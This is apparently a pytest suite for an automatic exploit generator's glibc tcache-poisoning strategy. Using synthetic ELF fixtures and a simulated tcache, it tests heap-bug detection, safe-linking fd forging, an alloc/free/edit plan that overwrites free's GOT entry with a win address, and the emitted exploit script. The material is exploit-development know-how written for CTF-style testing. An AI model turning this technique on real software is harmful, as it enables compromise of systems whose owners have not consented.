"""Phase 47 tests: glibc heap strategy family (tcache poisoning).

Fixtures are hand-built ELF64 executables (no gcc, no real glibc needed): a
minimal dynamic image whose .dynsym declares UNDEF STT_FUNC imports with
.rela.plt JUMP_SLOT relocations, mirroring the loader's pyelftools import
scan. The payload math is validated against a small tcache model
(FakeTcache), not against a real glibc heap.
"""

from __future__ import annotations

import platform
import struct
from pathlib import Path

from triage_web.autopwn import registry, strat_heap
from triage_web.loader import BinaryLoader

ET_EXEC = 2
ET_DYN = 3
BASE = 0x400000
TARGET = 0x404018
WIN = 0x401160
SIZE = 0x88
_GLIBC_235 = b"GNU C Library (Ubuntu GLIBC 2.35-0ubuntu3.6) stable release version 2.35."
_GLIBC_225 = b"GNU C Library (Ubuntu GLIBC 2.25-0ubuntu4) stable release version 2.25."


# --------------------------------------------------------------------------
# hand-built ELF64 fixture (dynamic enough for the pyelftools import scan)
# --------------------------------------------------------------------------


def _build_dyn_elf(
    path: Path,
    imports: tuple[str, ...] = ("malloc", "free"),
    funcs: tuple[tuple[str, int], ...] = (),
    e_type: int = ET_EXEC,
    with_fmt: bool = True,
    blob: bytes | None = None,
) -> Path:
    """Minimal ELF64 dynamic executable: one R+X PT_LOAD, .dynsym with UNDEF
    STT_FUNC imports plus defined STT_FUNC symbols, .rela.plt JUMP_SLOTs and
    a string blob (a "%s" format among the menu strings when with_fmt)."""
    strtab = bytearray(b"\x00")

    def add_str(name: str) -> int:
        off = len(strtab)
        strtab.extend(name.encode() + b"\x00")
        return off

    syms = [struct.pack("<IBBHQQ", 0, 0, 0, 0, 0, 0)]  # null symbol
    for name in imports:
        syms.append(struct.pack("<IBBHQQ", add_str(name), 0x12, 0, 0, 0, 0))
    for name, addr in funcs:
        syms.append(struct.pack("<IBBHQQ", add_str(name), 0x12, 0, 4, addr, 16))
    if blob is None:
        blob = b"menu:\x001. alloc\x002. free\x003. edit\x004. print\x00password\x00"
    if with_fmt:
        blob += b"%s\x00"
    rela = b"".join(
        struct.pack("<QQq", BASE + 0x800 + 8 * (i + 1), ((i + 1) << 32) | 7, 0) for i in range(len(imports))
    )
    plt = b"\xf4" * 0x40

    def aligned(n: int, a: int = 8) -> int:
        return (n + a - 1) // a * a

    blob_off = 64 + 56
    rela_off = aligned(blob_off + len(blob))
    plt_off = aligned(rela_off + len(rela), 16)
    dynsym_off = aligned(plt_off + len(plt))
    dynstr_off = dynsym_off + 24 * len(syms)
    shstr = bytearray(b"\x00")

    def add_shname(n: str) -> int:
        o = len(shstr)
        shstr.extend(n.encode() + b"\x00")
        return o

    sh_names = [
        add_shname(".dynsym"),
        add_shname(".dynstr"),
        add_shname(".rela.plt"),
        add_shname(".plt"),
        add_shname(".shstrtab"),
    ]
    shstr_off = aligned(dynstr_off + len(strtab))
    shoff = aligned(shstr_off + len(shstr))
    shnum = 6
    total = shoff + 64 * shnum

    ident = b"\x7fELF" + bytes([2, 1, 1, 0]) + bytes(8)
    ehdr = ident + struct.pack("<HHIQQQIHHHHHH", e_type, 62, 1, BASE + 0x40, 64, shoff, 0, 64, 56, 1, 64, shnum, 5)
    phdr = struct.pack("<IIQQQQQQ", 1, 5, 0, BASE, BASE, total, total, 0x1000)
    shdrs = [
        struct.pack("<IIQQQQIIQQ", *([0] * 10)),
        struct.pack(  # .dynsym
            "<IIQQQQIIQQ", sh_names[0], 11, 0, BASE + dynsym_off, dynsym_off, 24 * len(syms), 2, 1, 8, 24
        ),
        struct.pack("<IIQQQQIIQQ", sh_names[1], 3, 0, BASE + dynstr_off, dynstr_off, len(strtab), 0, 0, 1, 0),
        struct.pack("<IIQQQQIIQQ", sh_names[2], 4, 0, BASE + rela_off, rela_off, len(rela), 1, 0, 8, 24),
        struct.pack("<IIQQQQIIQQ", sh_names[3], 1, 6, BASE + plt_off, plt_off, len(plt), 0, 0, 16, 0),
        struct.pack("<IIQQQQIIQQ", sh_names[4], 3, 0, 0, shstr_off, len(shstr), 0, 0, 1, 0),
    ]
    data = bytearray(total)
    data[0:64] = ehdr
    data[64:120] = phdr
    data[blob_off : blob_off + len(blob)] = blob
    data[rela_off : rela_off + len(rela)] = rela
    data[plt_off : plt_off + len(plt)] = plt
    data[dynsym_off : dynsym_off + 24 * len(syms)] = b"".join(syms)
    data[dynstr_off : dynstr_off + len(strtab)] = strtab
    data[shstr_off : shstr_off + len(shstr)] = shstr
    for i, sh in enumerate(shdrs):
        data[shoff + 64 * i : shoff + 64 * (i + 1)] = sh
    path.write_bytes(bytes(data))
    return path


# --------------------------------------------------------------------------
# tcache model (just enough of glibc 2.26+ to replay a PoisonPlan)
# --------------------------------------------------------------------------


class FakeTcache:
    """LIFO per-size bin with optional fd mangling on pop. Dangling program
    indices stay addressable after free (the UAF primitive the exploit needs)."""

    CHUNK_STEP = 0x90

    def __init__(self, safe_linking: bool, heap_base: int = 0x5555_0000):
        self.safe_linking = safe_linking
        self.next_chunk = heap_base
        self.bins: dict[int, list[int]] = {}
        self.notes: dict[int, int] = {}
        self.sizes: dict[int, int] = {}
        self.mem: dict[int, bytearray] = {}
        self.last_alloc: int | None = None

    def _write(self, addr: int, data: bytes) -> None:
        buf = self.mem.setdefault(addr, bytearray(self.CHUNK_STEP))
        buf[: len(data)] = data

    def alloc(self, idx: int, size: int, data: bytes = b"") -> int:
        self.sizes[idx] = size
        bin_ = self.bins.setdefault(size, [])
        if bin_:
            head = bin_.pop(0)
            stored = int.from_bytes(self.mem.get(head, bytearray(8))[:8], "little")
            fd = (head >> 12) ^ stored if self.safe_linking else stored
            if fd:
                bin_.insert(0, fd)
            addr = head
        else:
            addr = self.next_chunk
            self.next_chunk += self.CHUNK_STEP
        self.notes[idx] = addr
        self.mem.setdefault(addr, bytearray(self.CHUNK_STEP))
        if data:
            self._write(addr, data)
        self.last_alloc = addr
        return addr

    def free(self, idx: int) -> None:
        addr = self.notes[idx]
        self._write(addr, b"\x00" * 8)
        self.bins.setdefault(self.sizes[idx], []).insert(0, addr)

    def edit(self, idx: int, data: bytes) -> None:
        self._write(self.notes[idx], data)  # UAF: edits reach freed chunks


def _replay(model: FakeTcache, steps, fd: int, value: int) -> None:
    for s in steps:
        data = s.data.replace(strat_heap.PH_FD, struct.pack("<Q", fd))
        data = data.replace(strat_heap.PH_VALUE, struct.pack("<Q", value))
        if s.op == "alloc":
            model.alloc(s.idx, s.size, data)
        elif s.op == "free":
            model.free(s.idx)
        elif s.op == "edit":
            model.edit(s.idx, data)


def _view_of(fx: Path, companions: dict[str, str] | None = None):
    ldr = BinaryLoader(str(fx))
    try:
        return registry.build_view(ldr, companions=companions)
    finally:
        ldr.close()


# --------------------------------------------------------------------------
# detection
# --------------------------------------------------------------------------


def test_glibc_version_from_bytes():
    assert strat_heap.glibc_version_from_bytes(_GLIBC_235) == (2, 35)
    assert strat_heap.glibc_version_from_bytes(b"GNU C Library stable release version 2.31.") == (2, 31)
    assert strat_heap.glibc_version_from_bytes(b"") is None
    assert strat_heap.glibc_version_from_bytes(b"musl libc 1.2.3, no glibc banner here") is None


def test_heap_probe_positive(tmp_path):
    fx = _build_dyn_elf(tmp_path / "heapbin", imports=("malloc", "free", "__isoc99_scanf", "read", "puts"))
    probe = strat_heap.heap_probe(str(fx))
    assert probe is not None and probe.is_amd64_elf
    assert {"malloc", "free"} <= probe.heap_funcs
    assert probe.string_sink and probe.raw_sink and probe.write_primitive
    assert probe.glibc_version is None and probe.tcache is None and probe.safe_linking is None


def test_heap_probe_negative_without_heap_funcs(tmp_path):
    fx = _build_dyn_elf(tmp_path / "plain", imports=("puts", "printf"))
    probe = strat_heap.heap_probe(str(fx))
    assert probe is not None and not probe.heap_funcs
    assert not probe.write_primitive


def test_heap_probe_bundled_libc_version(tmp_path):
    fx = _build_dyn_elf(tmp_path / "heapbin")
    libc = tmp_path / "libc.so.6"
    libc.write_bytes(_GLIBC_235)
    probe = strat_heap.heap_probe(str(fx), {"libc": str(libc)})
    assert probe.glibc_version == (2, 35)
    assert probe.tcache is True and probe.safe_linking is True
    libc.write_bytes(_GLIBC_225)
    probe = strat_heap.heap_probe(str(fx), {"libc": str(libc)})
    assert probe.glibc_version == (2, 25)
    assert probe.tcache is False and probe.safe_linking is False


# --------------------------------------------------------------------------
# gating and scoring
# --------------------------------------------------------------------------


def test_no_heap_funcs_never_scored_or_planned(tmp_path):
    fx = _build_dyn_elf(tmp_path / "plain", imports=("puts", "printf"))
    view = _view_of(fx)
    assert registry._score_heap(view) is None
    assert "heap" not in {p.name for p in registry.plan(view)}


def test_score_none_without_any_input_signal(tmp_path):
    # heap funcs but no stdin import and no password/enter strings: the family
    # needs a way to drive the menu
    fx = _build_dyn_elf(tmp_path / "quiet", imports=("malloc", "free", "puts"), with_fmt=False, blob=b"")
    view = _view_of(fx)
    assert registry._score_heap(view) is None


def test_score_password_string_counts_as_input(tmp_path):
    # no stdin import, but a "password" string makes reads_input true
    # (registry contract); with an unknown libc version the tier is 45
    fx = _build_dyn_elf(tmp_path / "quiet", imports=("malloc", "free", "puts"))
    view = _view_of(fx)
    scored = registry._score_heap(view)
    assert scored is not None
    score, why = scored
    assert score == 45 and "unverified" in why


def test_score_none_when_win_path_exists(tmp_path):
    fx = _build_dyn_elf(tmp_path / "winbin", imports=("malloc", "free", "read"), funcs=(("get_flag", 0x401200),))
    view = _view_of(fx)
    assert view.has_win
    assert registry._score_heap(view) is None


def test_score_none_when_no_tcache(tmp_path):
    fx = _build_dyn_elf(tmp_path / "heapbin", imports=("malloc", "free", "read"))
    libc = tmp_path / "libc.so.6"
    libc.write_bytes(_GLIBC_225)
    view = _view_of(fx, {"libc": str(libc)})
    assert registry._score_heap(view) is None


def test_score_tier_55_with_primitives_and_libc(tmp_path):
    fx = _build_dyn_elf(tmp_path / "heapbin", imports=("malloc", "free", "__isoc99_scanf", "read"))
    libc = tmp_path / "libc.so.6"
    libc.write_bytes(_GLIBC_235)
    view = _view_of(fx, {"libc": str(libc)})
    scored = registry._score_heap(view)
    assert scored is not None
    score, why = scored
    assert score == 55
    assert "2.35" in why and "tcache" in why


def test_score_tier_45_without_libc_confidence(tmp_path):
    fx = _build_dyn_elf(tmp_path / "heapbin", imports=("malloc", "free", "__isoc99_scanf", "read"))
    view = _view_of(fx)
    scored = registry._score_heap(view)
    assert scored is not None
    score, why = scored
    assert score == 45
    assert "unverified" in why


def test_score_tier_45_without_write_primitive(tmp_path):
    fx = _build_dyn_elf(tmp_path / "heapbin", imports=("malloc", "free", "__isoc99_scanf"), with_fmt=False)
    libc = tmp_path / "libc.so.6"
    libc.write_bytes(_GLIBC_235)
    view = _view_of(fx, {"libc": str(libc)})
    scored = registry._score_heap(view)
    assert scored is not None
    score, why = scored
    assert score == 45
    assert "no obvious write-into-heap primitive" in why


def test_heap_below_stack_family_when_co_fired(tmp_path):
    fx = _build_dyn_elf(tmp_path / "heapbin", imports=("malloc", "free", "__isoc99_scanf", "read", "puts"))
    libc = tmp_path / "libc.so.6"
    libc.write_bytes(_GLIBC_235)
    view = _view_of(fx, {"libc": str(libc)})
    plans = registry.plan(view)
    scores = {p.name: p.score for p in plans}
    assert scores["heap"] == 55
    assert scores["heap"] < 63  # below the pie_ret2libc floor: family contract
    assert "ret2libc" in scores and scores["ret2libc"] == 65
    names = [p.name for p in plans]
    assert names.index("heap") > names.index("ret2libc")


# --------------------------------------------------------------------------
# payload core
# --------------------------------------------------------------------------


def test_forge_tcache_fd():
    chunk = 0x5555_5555_52A0
    assert strat_heap.forge_tcache_fd(TARGET, chunk, True) == (chunk >> 12) ^ TARGET
    assert strat_heap.forge_tcache_fd(TARGET, None, True) is None  # honest: no guess
    assert strat_heap.forge_tcache_fd(TARGET, None, False) == TARGET
    assert strat_heap.forge_tcache_fd(TARGET, None, None) == TARGET


def test_poison_fd_candidates():
    assert strat_heap.poison_fd_candidates(TARGET, None, False) == (TARGET,)
    assert strat_heap.poison_fd_candidates(TARGET, None, True) == ()
    chunk = 0x5555_0000_0123
    both = strat_heap.poison_fd_candidates(TARGET, chunk, None)
    assert both == (TARGET, (chunk >> 12) ^ TARGET)


def test_plan_shape():
    trigger = strat_heap.HeapStep("free", 0)
    plan = strat_heap.tcache_poison_plan(TARGET, WIN, safe_linking=False, trigger=trigger)
    assert plan is not None
    assert [s.op for s in plan.steps] == [
        "alloc",
        "alloc",
        "free",
        "free",
        "edit",
        "alloc",
        "alloc",
        "free",
    ]
    assert plan.steps[4].data == strat_heap.PH_FD
    assert plan.steps[6].data == strat_heap.PH_VALUE
    assert plan.steps[6].idx == 3
    assert plan.fd_variants == (TARGET,)
    assert plan.target == TARGET and plan.value == WIN
    # mangled fd required but no chunk address: honest None
    assert strat_heap.tcache_poison_plan(TARGET, WIN, safe_linking=True, chunk_addr=None) is None


def test_model_replay_unmangled():
    plan = strat_heap.tcache_poison_plan(TARGET, WIN, safe_linking=False, trigger=strat_heap.HeapStep("free", 0))
    model = FakeTcache(safe_linking=False)
    _replay(model, plan.steps, fd=TARGET, value=WIN)
    assert model.last_alloc == TARGET
    assert int.from_bytes(model.mem[TARGET][:8], "little") == WIN


def test_model_replay_safe_linking():
    model = FakeTcache(safe_linking=True)
    model.alloc(0, SIZE)
    model.alloc(1, SIZE)
    chunk_b = model.notes[1]
    fd = strat_heap.forge_tcache_fd(TARGET, chunk_b, True)
    assert fd == (chunk_b >> 12) ^ TARGET
    plan = strat_heap.tcache_poison_plan(TARGET, WIN, safe_linking=True, chunk_addr=chunk_b)
    assert plan is not None and plan.fd_variants == (fd,)
    _replay(model, plan.steps, fd=fd, value=WIN)
    assert model.last_alloc == TARGET


def test_model_rejects_wrong_encoding():
    # a safe-linking build fed the raw fd: the pop decodes garbage and misses
    model = FakeTcache(safe_linking=True)
    model.alloc(0, SIZE)
    model.alloc(1, SIZE)
    plan = strat_heap.tcache_poison_plan(TARGET, WIN, safe_linking=False)
    assert plan is not None
    _replay(model, plan.steps, fd=TARGET, value=WIN)
    assert model.last_alloc != TARGET


# --------------------------------------------------------------------------
# solve: honest declines and emitted script
# --------------------------------------------------------------------------


def _patch_no_runtime(monkeypatch):
    monkeypatch.setattr(platform, "system", lambda: "Darwin")


def test_solve_rejects_non_elf(tmp_path):
    bad = tmp_path / "notelf.bin"
    bad.write_bytes(b"MZ" + bytes(64))
    r = strat_heap.solve_heap(str(bad))
    assert not r.ok
    assert "not an elf" in r.reason
    assert r.script is None


def test_solve_rejects_without_heap_funcs(tmp_path):
    fx = _build_dyn_elf(tmp_path / "plain", imports=("puts", "printf"))
    r = strat_heap.solve_heap(str(fx))
    assert not r.ok
    assert "no heap functions" in r.reason


def test_solve_pie_declines_honestly(tmp_path):
    fx = _build_dyn_elf(tmp_path / "piebin", imports=("malloc", "free", "read"), e_type=ET_DYN)
    r = strat_heap.solve_heap(str(fx))
    assert not r.ok
    assert "pie" in r.reason.lower()


def test_solve_no_runtime_honest_reason(tmp_path, monkeypatch):
    fx = _build_dyn_elf(tmp_path / "heapbin", imports=("malloc", "free", "read", "puts"), funcs=(("reward", WIN),))
    _patch_no_runtime(monkeypatch)
    r = strat_heap.solve_heap(str(fx))
    assert not r.ok
    assert "no local execution environment" in r.reason
    assert r.script is not None
    assert r.target == f"free@{0x400810:#x} value={WIN:#x}"


def test_emitted_script_content(tmp_path, monkeypatch):
    imports = ("malloc", "free", "read", "puts")
    fx = _build_dyn_elf(tmp_path / "heapbin", imports=imports, funcs=(("reward", WIN),))
    _patch_no_runtime(monkeypatch)
    r = strat_heap.solve_heap(str(fx))
    assert r.script is not None
    s = r.script
    got_slot = BASE + 0x800 + 8 * (imports.index("free") + 1)
    assert f"TARGET = {got_slot}" in s
    assert f"VALUE = {WIN}" in s
    assert "H-MENU-FAIL" in s and "H-MISS" in s and "H-FLAG" in s and "H-FD-VARIANT" in s
    assert strat_heap.PH_FD.decode() in s and strat_heap.PH_VALUE.decode() in s
    assert "FDS = [TARGET]" in s or f"FDS = [{got_slot}]" in s
    assert "\u2014" not in s  # no em-dashes: parity guard on generated output
    assert "\u2013" not in s


def test_solve_safelinking_note_and_no_static_fd(tmp_path, monkeypatch):
    fx = _build_dyn_elf(tmp_path / "heapbin", imports=("malloc", "free", "read"), funcs=(("reward", WIN),))
    libc = tmp_path / "libc.so.6"
    libc.write_bytes(b"GNU C Library (Ubuntu GLIBC 2.36-0ubuntu3) stable release version 2.36.")
    _patch_no_runtime(monkeypatch)
    r = strat_heap.solve_heap(str(fx), companions={"libc": str(libc)})
    assert r.script is not None
    assert "mangles tcache fd" in r.script
    assert r.fd_variants == 0  # plain fd known useless; leak-derived only


# --------------------------------------------------------------------------
# registry wiring
# --------------------------------------------------------------------------


def test_registry_wiring():
    assert registry._BY_NAME["heap"].name == "heap"
    assert registry.is_remote_capable("heap") is True
    # appended at the END of STRATEGIES so a concurrent lane adding entries
    # mid-list does not conflict (pivot and triton_concolic follow the same
    # discipline)
    names = [s.name for s in registry.STRATEGIES]
    assert names[-10] == "heap" and names[-9] == "pivot"
